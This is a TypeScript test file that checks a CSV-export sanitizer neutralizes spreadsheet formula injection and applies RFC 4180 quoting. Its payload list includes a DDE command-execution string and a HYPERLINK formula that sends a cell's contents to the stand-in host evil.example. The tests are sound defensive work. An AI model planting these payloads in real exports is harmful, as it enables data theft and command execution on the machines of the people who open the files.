// SPDX-License-Identifier: AGPL-3.0-or-later
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import test from 'node:test';
import { csvCell, csvCellQuoted, neutralizeCsvFormula } from './csv-safe.ts';

const PAYLOADS = [
  "=cmd|'/c calc'!A0",
  '=HYPERLINK("https://evil.example/?"&A1,"x")',
  '@SUM(1+9)*cmd',
  '+1+1',
  '-1+1',
  '-cmd',
  '  =1+1',
  ' @SUM(A1)',
  '\tplain',
  "'=already",
];

/** Shared with nanosiem-core/src/csv_safe.rs, so both sides stay the same. */
const EMBEDDED: Array<{ value: string; csv: string }> = JSON.parse(
  readFileSync(new URL('../../../nanosiem-core/src/csv_safe_cases.json', import.meta.url), 'utf8')
).cases;

test('a formula after an embedded separator is neutralized (NAN-6321)', () => {
  assert.ok(EMBEDDED.length > 20);
  for (const { value, csv } of EMBEDDED) assert.equal(neutralizeCsvFormula(value), csv, JSON.stringify(value));
});

test('many tabs stay linear', () => {
  assert.equal(neutralizeCsvFormula(`x${'\t-a'.repeat(100_000)}|`), `x${"\t'-a".repeat(100_000)}|`);
});

test('every formula lead is neutralized, behind whitespace and control characters too', () => {
  for (const p of PAYLOADS) {
    assert.equal(neutralizeCsvFormula(p), `'${p}`, JSON.stringify(p));
    assert.ok(csvCell(p).replace(/^"/u, '').startsWith("'"), JSON.stringify(p));
    assert.ok(csvCellQuoted(p).startsWith(`"'`), JSON.stringify(p));
  }
});

test('plain text and genuine numbers are untouched; RFC 4180 quoting applies', () => {
  for (const v of ['', 'ordinary', 'a-b', 'x=1', '-5', '-1.25', '+3e2', "'hello", "'-5"]) {
    assert.equal(neutralizeCsvFormula(v), v, JSON.stringify(v));
  }
  assert.equal(csvCell('a,"b"'), '"a,""b"""');
  assert.equal(csvCell('=a,b'), `"'=a,b"`);
  assert.equal(csvCell(null), '');
  assert.equal(csvCell(-5), '-5');
});
